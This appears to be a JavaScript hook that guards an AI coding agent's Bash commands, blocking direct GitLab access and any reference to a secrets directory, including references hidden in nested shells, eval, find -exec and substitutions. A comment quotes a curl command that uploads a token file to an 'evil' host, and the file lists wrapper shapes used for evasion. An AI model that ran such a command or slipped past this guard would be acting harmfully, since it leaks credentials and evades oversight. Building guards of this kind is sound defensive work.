 * `!shellTokenize || !commandResolve` guard used to return `allow()`. One
 * broken shared file thereby disarmed BOTH this hook and
 * `commit-message-guard.cjs` (they share the same two modules) at once — the
 * exact shared-blast-radius risk #273's own header discusses for
 * `SECRETS_PATH_RE`, but for THIS pair of modules the sharing decision
 * itself (#276 rework r1, see "Wrapper resolution" above) is still correct;
 * what was missing was making the shared module's own absence fail closed,
 * not undoing the sharing. `main()` now denies the ENTIRE command outright
 * (`MODULE_LOAD_FAILURE_MESSAGE` below) whenever either `shellTokenize` or
 * `commandResolve` is `null` — not a narrower, hand-approximated check for
 * just `glab`/`curl`/secrets, because approximating `resolveCommand()` by
 * hand here (to spare an unrelated `ls`, say) would be exactly the
 * "hand-derived second copy" defect class this file's own header already
 * rejects for the wrapper table itself ("Why an enumeration, and what it
 * does not catch" above) — reproduced at the very point meant to catch that
 * class of module failing. **The `git` carve-out does NOT apply in this
 * degraded state**, on purpose: the carve-out is itself computed by the
 * now-unavailable `resolveCommand()`, so there is no reliable way left to
 * tell a `git` invocation apart from anything else without re-deriving that
 * resolution by hand — see `commit-message-guard.cjs`'s own header for why
 * ITS fail-closed scope is narrower than "every Bash command" (a decision
 * that hook can make and this one cannot, because its own checks are not
 * scoped to one subcommand family the way that hook's are).
 *
 * Fail-open by design, on every unexpected path OUTSIDE the three
 * deliberately fail-CLOSED legs documented above (host discovery,
 * secrets-path matching, and module load failure): malformed/unreadable
 * stdin, or an exception anywhere in the matching logic itself. A guard
 * that can itself block every Bash call in a session is worse than the
 * direct-GitLab-access hole it exists to close — EXCEPT for those three
 * legs, where the opposite failure direction is the one that actually
 * defeats the guard's own purpose, as documented above.
 */

'use strict';

const fs = require('fs');

let shellTokenize;
try {
  shellTokenize = require('./shell-tokenize.cjs');
} catch {
  shellTokenize = null;
}

// Wrapper resolution — SHARED with commit-message-guard.cjs, see the header
// comment above ("Wrapper resolution — SHARED with commit-message-guard.cjs").
// `require()`d the same defensive way as shellTokenize — commandResolve is
// null when the module cannot be loaded — but as of #276 rework r2 the
// FAILURE DIRECTION on either one being null is CLOSED, not open: see
// main()'s own check below and the header comment's "Module load failure —
// fail CLOSED" paragraph. EVERY check this hook makes (the `glab` denial,
// the `curl`/`wget` host match, and the secrets-path scan) reads its
// `command`/`args` off `resolveCommand()`, so losing either module leaves
// nothing left to verify anything with — allowing in that state would be
// indistinguishable from "checked, found nothing" (the #275 lesson, applied
// a third time in this file).
let commandResolve;
try {
  commandResolve = require('./command-resolve.cjs');
} catch {
  commandResolve = null;
}

// Host discovery — extracted to its own module in #259 rework r3 so
// `bootstrap.sh`'s vendor-time arming decision (`mcpJsonCommitted()`) can
// `require()` and call the EXACT SAME `discoverGitlabHostResult()` this
// hook uses at runtime, rather than a separately-maintained check that
// only happened to agree with it — see that module's own header comment
// for the full rationale. Loaded the same fail-open-by-default-EXCEPT-here
// way as `shellTokenize` above, but the fallback direction is the OPPOSITE
// one: losing this module must not silently widen the allow side of the
// one leg (`curl`/`wget` host matching) it feeds — see "Host discovery,
// fail-closed" below — so a load failure here falls back to a function
// that always reports the host as indeterminate, not to `allow()`.
let discoverGitlabHostResult;
try {
  ({ discoverGitlabHostResult } = require('./gitlab-host-discovery.cjs'));
} catch {
  discoverGitlabHostResult = () => ({ known: false });
}

// Rule-hit journal (#719): one line per deny, fail-safe — a journal failure
// (or a missing module) never changes this hook's verdict.
let ruleHitJournal = null;
try {
  ruleHitJournal = require('../rule-hit-journal.cjs');
} catch {
  ruleHitJournal = null;
}

function recordRuleHit(rule, payload) {
  try {
    if (ruleHitJournal && typeof rule === 'string') {
      ruleHitJournal.record({ source: 'gitlab-fence', rule: 'gitlab-fence:' + rule, kind: 'deny', payload });
    }
  } catch {
    // never let journaling affect the verdict
  }
}

function allow() {
  process.exit(0);
}

function deny(reason, rule, payload) {
  recordRuleHit(rule, payload);
  process.stdout.write(
    JSON.stringify({
      hookSpecificOutput: {
        hookEventName: 'PreToolUse',
        permissionDecision: 'deny',
        permissionDecisionReason: reason,
      },
    }),
  );
  process.exit(0);
}

function readStdin() {
  try {
    return fs.readFileSync(0, 'utf8');
  } catch {
    return '';
  }
}

const CURL_LIKE = new Set(['curl', 'wget']);
// SHELL_WRAPPERS / MAX_RECURSION_DEPTH — SHARED with commit-message-guard.cjs,
// see the header comment above ("Wrapper resolution — SHARED with
// commit-message-guard.cjs") and ./command-resolve.cjs's own header.
const SHELL_WRAPPERS = commandResolve ? commandResolve.SHELL_WRAPPERS : new Set();
const MAX_RECURSION_DEPTH = commandResolve ? commandResolve.MAX_RECURSION_DEPTH : 12;

// `.claude/secrets` anywhere in a command or argument token — see the
// header comment ("Secrets-path matching") for why this is not
// `.pat`-specific and no longer gated by a "reading command" allowlist.
// Deliberately NOT anchored to a preceding `/`/start-of-string boundary
// (unlike the pre-rework version of this regex): a curl upload argument
// like `file=@.claude/secrets/gitlab/coder.pat` has `@` immediately before
// the path, not a slash, and a stricter anchor would have missed exactly
// the exfiltration shape this rework exists to catch (#259 rework r1,
// found empirically: `curl -F file=@.claude/secrets/... http://evil...`
// was allowed under the old anchored regex during this fix's own
// development). A looser match only widens the deny side, never the allow
// side, so the false-positive risk (matching inside some unrelated longer
// path that happens to contain the literal substring `.claude/secrets/`)
// is accepted.
const SECRETS_PATH_RE = /\.claude[\\/]secrets(?:[\\/]|$)/i;

// commandAndArgs() / resolveEnvCommand() / skipLeadingFlags() /
// PROCESS_WRAPPER_RESOLVERS / resolveCommand() / findShellDashC() used to be
// defined here inline (#259 rework r2/r3). They now live in
// `./command-resolve.cjs` (required near the top of this file, alongside
// `shellTokenize`) — SHARED with commit-message-guard.cjs, see the header
// comment above ("Wrapper resolution — SHARED with commit-message-guard.cjs")
// and that module's own header comment for the full contract.
const resolveCommand = commandResolve && commandResolve.resolveCommand;
const findShellDashC = commandResolve && commandResolve.findShellDashC;

/**
 * `find`'s `-exec`/`-execdir`/`-ok`/`-okdir` clause — a structurally
 * different wrapped-command shape from every resolver above (see the header
 * comment): the wrapped command starts right after the flag, not at a fixed
 * leading position, and runs to a literal `;` or `+` terminator TOKEN
 * (already dequoted by the shared tokenizer — a shell-escaped `\;` on the
 * original command line arrives here as the single-character token `;`,
 * not a segment-splitting operator). Returns an array of token arrays, one
 * per `-exec`-family clause found (there can be more than one); a clause
 * with no terminator before the end of `args` (malformed `find` usage, or a
 * find expression this hook does not otherwise try to validate) still
 * yields whatever tokens follow the flag, the same fail-toward-checking
 * direction as everything else in this file.
 */
const FIND_EXEC_FLAGS = new Set(['-exec', '-execdir', '-ok', '-okdir']);
function extractFindExecSegments(args) {
  const segments = [];
  for (let i = 0; i < args.length; i++) {
    if (!FIND_EXEC_FLAGS.has(args[i])) continue;
    let j = i + 1;
    while (j < args.length && args[j] !== ';' && args[j] !== '+') j++;
    if (j > i + 1) segments.push(args.slice(i + 1, j));
    i = j; // resume scanning after this clause's terminator (multiple -exec clauses)
  }
  return segments;
}

// bareHost() / readCommittedMcpJson() / expandLoopbackAliases() /
// discoverGitlabHostResult() used to be defined here inline. They now live
// in `./gitlab-host-discovery.cjs` (required near the top of this file,
// alongside `shellTokenize`) — see that module's own header comment for
// why (#259 rework r3: `bootstrap.sh`'s vendor-time arming decision needs
// to call the EXACT SAME function this hook calls at runtime, not a
// separately-maintained copy of it).

/** True when `argToken` contains any of `hostPatterns` (case-insensitive substring, on ONE already-tokenized argument). */
function argMatchesHost(argToken, hostPatterns) {
  const lower = argToken.toLowerCase();
  for (const p of hostPatterns) {
    if (lower.includes(p.toLowerCase())) return true;
  }
  return false;
}

const GLAB_DENY_MESSAGE =
  '**Blocked: `glab` reaches GitLab directly, bypassing the mcp-gitlab fence (#248/#259).** Every ' +
  'operation this project needs is one of the `mcp__mcp-gitlab-<role>__*` tools instead: `work_item_*` ' +
  '(create/get/list/update/children) for Issues/Tasks, `mr_*` (create/get/list/update/merge/' +
  'discussions/label_verify/thread_create/thread_reply/thread_resolve) for merge requests, ' +
  '`label_*`/`labels_ensure` for labels, `item_close`/`item_reopen`/`item_block`/`item_unblock` for ' +
  'state, `release_create`/`tag_create` for releases, `branch_*`/`pipeline_*`/`milestone_*`/`job_log`/' +
  '`report_*`/`comment_*`/`park_*`/`status_transition`/`handoff_*` for everything else. See ' +
  '`docs/mcp-gitlab.md` for the full inventory. If none of these covers what you actually need, that ' +
  'is a missing MCP tool to raise, not a reason to fall back to `glab` — the only carve-out this fence ' +
  'recognizes is `git` itself.';

function curlDenyMessage(hostHit) {
  return (
    '**Blocked: direct HTTP call to the project\'s GitLab host (`' + hostHit + '`) bypasses the ' +
    'mcp-gitlab fence (#248/#259).** Use the `mcp__mcp-gitlab-<role>__*` tools instead of `curl`/' +
    '`wget` against it — see `docs/mcp-gitlab.md` for the full inventory. If no existing tool covers ' +
    'the call you are trying to make, that is a missing MCP tool to raise, not a reason to reach for ' +
    '`curl`/`wget` directly. The only carve-out this fence recognizes is `git` itself.'
  );
}

const CURL_HOST_UNKNOWN_MESSAGE =
  '**Blocked: direct `curl`/`wget` call — this project\'s GitLab host could not be determined.** ' +
  '`.mcp.json` at this branch\'s git HEAD is missing, unreadable, malformed, or declares more than one ' +
  'distinct `MCP_GITLAB_HOST` value, so the mcp-gitlab fence (#248/#259) cannot tell this call apart ' +
  'from a direct GitLab access it exists to deny — a configuration failure never results in a permitted ' +
  'call. Fix `.mcp.json` (and commit it — this hook reads git HEAD, never an uncommitted working-tree ' +
  'edit) if this call was actually meant to reach GitLab, or use the `mcp__mcp-gitlab-<role>__*` tools ' +
  'instead. If this call genuinely targets an unrelated host, it is still denied while the ' +
  'configuration cannot confirm that — the only carve-out this fence recognizes is `git` itself.';

// #276 rework r2 — see the header comment, "Module load failure — fail
// CLOSED", and the require block above.
const MODULE_LOAD_FAILURE_MESSAGE =
  '**Blocked: this project\'s GitLab-access safety checks could not load.** ' +
  '`tooling/hooks/shell-tokenize.cjs` and/or `tooling/hooks/command-resolve.cjs` — the shared modules ' +
  'EVERY check this hook (`gitlab-fence.cjs`) makes resolves through (the `glab` denial, the `curl`/' +
  '`wget` host match, and the secrets-path scan alike) — failed to `require()`. There is no partial ' +
  'check left to fall back to, so ALL Bash commands are denied, without exception (the `git` carve-out ' +
  'included — it too is computed by the now-unavailable resolver, and approximating it by hand here ' +
  'would just be a second, hand-derived copy of the resolution this file already spent multiple review ' +
  'rounds extracting OUT of itself). A missing or corrupted shared module must not be indistinguishable ' +
  'from "checked, found nothing" (`.claude/project_params.md` §4, the #275 lesson). Restore or fix ' +
  '`tooling/hooks/command-resolve.cjs` (and/or `tooling/hooks/shell-tokenize.cjs`) and retry.';

const PAT_DENY_MESSAGE =
  '**Blocked: this command references a path under the secrets directory.** The mcp-gitlab server ' +
  'already reads its own role\'s token directly — nothing an agent needs to do requires referencing the ' +
  'token file (#248/#259: a session that can reach the file has not been deprived of anything). This ' +
  'applies to ANY command that names such a path, not only a "reading" one — the only carve-out this ' +
  'fence recognizes anywhere is `git` itself. If a command genuinely needs a human\'s credential outside ' +
  'the MCP\'s coverage, compose it as text and hand it to the human to run in their OWN external ' +
  'terminal — never paste it back into this session with the `!` prefix, which goes through the Bash ' +
  'tool and is denied by this very hook. See the "Escape hatch" section of `docs/mcp-gitlab.md`.';

/**
 * Evaluates ONE already-tokenized segment (a `find -exec` clause's own
 * tokens, or a top-level/`-c`-nested/`eval`-nested segment handed in by
 * `evaluateCommandString()` below) against every check this hook makes.
 * Returns `null` on allow, or a deny-message string. `depth` bounds EVERY
 * kind of recursion this function can trigger — a `sh -c`/`bash -c` inner
 * string, an `eval` operand string (both via `evaluateCommandString()`, added
 * #276 rework r2), and a `find -exec` clause (via itself, directly) — against
 * the same `MAX_RECURSION_DEPTH`, so no shape can be chained arbitrarily deep.
 * `rawSegment`, when provided, is the SAME segment's raw (pre-escape-
 * processing) token array, position-for-position aligned with `segment` —
 * see the header comment, "Secrets-path matching, RAW-TEXT leg" (#278) — and
 * is `undefined` for a `find -exec` clause (that leg's own documented,
 * accepted gap).
 */
function checkSegment(segment, depth, getHostResult, rawSegment) {
  const { command, args } = resolveCommand(segment);
  if (command === null) return null;
  const base = shellTokenize.commandBasename(command);

  // Carve-out: `git`, and only `git` — skip EVERY check below for this
  // segment, including BOTH secrets-path legs (see the header comment).
  if (base === 'git') return null;

  if (base === 'glab') return GLAB_DENY_MESSAGE;

  if (SECRETS_PATH_RE.test(command) || args.some((a) => SECRETS_PATH_RE.test(a))) {
    return PAT_DENY_MESSAGE;
  }

  // RAW-TEXT leg (#278) — see the header comment. Runs against the WHOLE
  // original segment's raw tokens, not the `env`/wrapper-narrowed
  // `command`/`args` above, since the point is to catch a secrets path an
  // escape-processed token no longer names at all.
  if (rawSegment && rawSegment.some((t) => SECRETS_PATH_RE.test(t))) {
    return PAT_DENY_MESSAGE;
  }

  if (CURL_LIKE.has(base)) {
    const hostResult = getHostResult();
    if (!hostResult.known) return CURL_HOST_UNKNOWN_MESSAGE;
    const hostHit = args.find((a) => argMatchesHost(a, hostResult.patterns));
    if (hostHit !== undefined) return curlDenyMessage(hostHit);
  }

  if (SHELL_WRAPPERS.has(base)) {
    const cIdx = findShellDashC(args);
    if (cIdx !== -1 && cIdx + 1 < args.length) {
      // Fail CLOSED at the bound: a `-c` string is content this
      // segment carries but the bound forbids inspecting; see
      // command-resolve.cjs's own header, "Recursion bound — fail CLOSED,
      // not open", for the full decision. Applied identically at every
      // recursion checkpoint in this function.
      if (depth >= MAX_RECURSION_DEPTH) return commandResolve.RECURSION_BOUND_DENY_MESSAGE;
      const inner = args[cIdx + 1];
      const nested = evaluateCommandString(inner, depth + 1, getHostResult);
      if (nested !== null) return nested;
    }
  }

  // `eval` — #276 rework r2, see command-resolve.cjs's own header, "eval and
  // exec". Its ENTIRE arg list (not a located flag's value, unlike the `-c`
  // case above) is the wrapped text, space-joined and re-parsed.
  if (commandResolve.EVAL_WRAPPERS.has(base)) {
    const evalString = commandResolve.evalOperandString(args);
    if (evalString !== null) {
      if (depth >= MAX_RECURSION_DEPTH) return commandResolve.RECURSION_BOUND_DENY_MESSAGE;
      const nested = evaluateCommandString(evalString, depth + 1, getHostResult);
      if (nested !== null) return nested;
    }
  }

  if (base === 'find') {
    const execSegments = extractFindExecSegments(args);
    if (execSegments.length > 0) {
      if (depth >= MAX_RECURSION_DEPTH) return commandResolve.RECURSION_BOUND_DENY_MESSAGE;
      for (const execArgs of execSegments) {
        const nested = checkSegment(execArgs, depth + 1, getHostResult);
        if (nested !== null) return nested;
      }
    }
  }

  return null;
}

/**
 * Evaluates one command-line STRING (the top-level `tool_input.command`, or
 * the inner string of a `sh -c "..."`/`bash -c "..."` recursion) against
 * every check this hook makes, by tokenizing it into segments and checking
 * each one with `checkSegment()` above. Returns `null` on allow, or a
 * deny-message string. `depth` bounds the `-c` recursion (see
 * `MAX_RECURSION_DEPTH`). Tokenizes `commandText` exactly ONCE, then groups
 * it into segments TWICE — once for the escape-processed `value` (the
 * normal, pre-#278 pipeline) and once for the raw source `raw` (#278's own
 * leg, see the header comment) — both calls share the same token array, so
 * the two segment arrays are shape-for-shape aligned and can be zipped by
 * index (`shellTokenize.groupSegments()`'s own header explains why).
 * Because this same function is what a `sh -c`/`bash -c` recursion re-enters
 * on its inner string (`checkSegment()` above), the raw-text leg applies at
 * every recursion level this way, not only at the top of the command line.
 */
function evaluateCommandString(commandText, depth, getHostResult) {
  const tokens = shellTokenize.tokenize(commandText);
  const segments = shellTokenize.groupSegments(tokens);
  const rawSegments = shellTokenize.groupSegments(tokens, 'raw');

  for (let i = 0; i < segments.length; i++) {
    const verdict = checkSegment(segments[i], depth, getHostResult, rawSegments[i]);
    if (verdict !== null) return verdict;
  }

  // #316 — recursively re-evaluate every $(...)/backtick substitution body
  // THIS level's own tokenize() pass surfaced, through this SAME function
  // (never a second, parallel path) — the identical treatment a `-c`/`eval`
  // string already gets above, reusing shell-tokenize.cjs's new
  // collectSubstitutions() rather than growing a bespoke scan here. Bounded
  // by the SAME MAX_RECURSION_DEPTH: fail CLOSED, not open, once the
  // bound is reached with a substitution body still left uninspected (see
  // command-resolve.cjs's own header for the full decision); when there is
  // no substitution/here-doc at this level at all, hitting the bound denies
  // nothing, there is simply nothing left uninspected.
  const substitutions = shellTokenize.collectSubstitutions(tokens);
  // #388 — recursively re-evaluate every here-doc body THIS level's own
  // tokenize() pass surfaced, through this SAME function, exactly the
  // treatment git-bans-guard.cjs's own evaluateCommandString() already gives
  // it (see the header comment, "Here-doc body recursion") — never a private
  // copy of that recursion. Combined with the substitution check above under
  // ONE bound check, mirroring that sibling exactly: a segment carrying
  // EITHER shape of unrecursed content at the bound fails CLOSED once, not
  // via two independently-triggered checks.
  const heredocs = shellTokenize.collectHeredocs(tokens);
  if (substitutions.length > 0 || heredocs.length > 0) {
    if (depth >= MAX_RECURSION_DEPTH) return commandResolve.RECURSION_BOUND_DENY_MESSAGE;
    for (const body of substitutions) {
      const verdict = evaluateCommandString(body, depth + 1, getHostResult);
      if (verdict !== null) return verdict;
    }
    for (const heredoc of heredocs) {
      const verdict = evaluateCommandString(heredoc.body, depth + 1, getHostResult);
      if (verdict !== null) return verdict;
    }
  }

  return null;
}

// Which leg of this hook produced `verdict` — the messages are module
// constants (or, for the curl host leg, the one remaining builder), so the
// leg is identified by identity, never by matching message text.
function legOf(verdict) {
  if (verdict === GLAB_DENY_MESSAGE) return 'glab-direct';
  if (verdict === PAT_DENY_MESSAGE) return 'pat-read';
  if (verdict === CURL_HOST_UNKNOWN_MESSAGE) return 'curl-host-unknown';
  if (verdict === MODULE_LOAD_FAILURE_MESSAGE) return 'module-load-failure';
  if (commandResolve && verdict === commandResolve.RECURSION_BOUND_DENY_MESSAGE) return 'recursion-bound';
  return 'curl-host';
}

function main() {
  let input;
  try {
    input = JSON.parse(readStdin());
  } catch {
    return allow();
  }

  const command = input && input.tool_input && input.tool_input.command;
  if (typeof command !== 'string' || command.trim() === '') return allow();

  // The shared tokenizer / wrapper-resolution modules failed to load at
  // require time — fail CLOSED, not open, as of #276 rework r2 (see the
  // header comment, "Module load failure — fail CLOSED"): every check this
  // hook makes depends on them, so there is nothing left to verify with.
  if (!shellTokenize || !commandResolve) return deny(MODULE_LOAD_FAILURE_MESSAGE, 'module-load-failure', input);

  // Host discovery shells out to `git`; compute it at most once per
  // invocation, and only if a curl/wget segment actually needs it.
  let hostResultCache;
  const getHostResult = () => {
    if (hostResultCache === undefined) hostResultCache = discoverGitlabHostResult();
    return hostResultCache;
  };

  const verdict = evaluateCommandString(command, 0, getHostResult);
  if (verdict !== null) return deny(verdict, legOf(verdict), input);
  return allow();
}

try {
  main();
} catch {
  // Fail-open on any unexpected error — same discipline as the other hooks
  // in this file's family: a broken guard must never block every Bash call.
  allow();
}
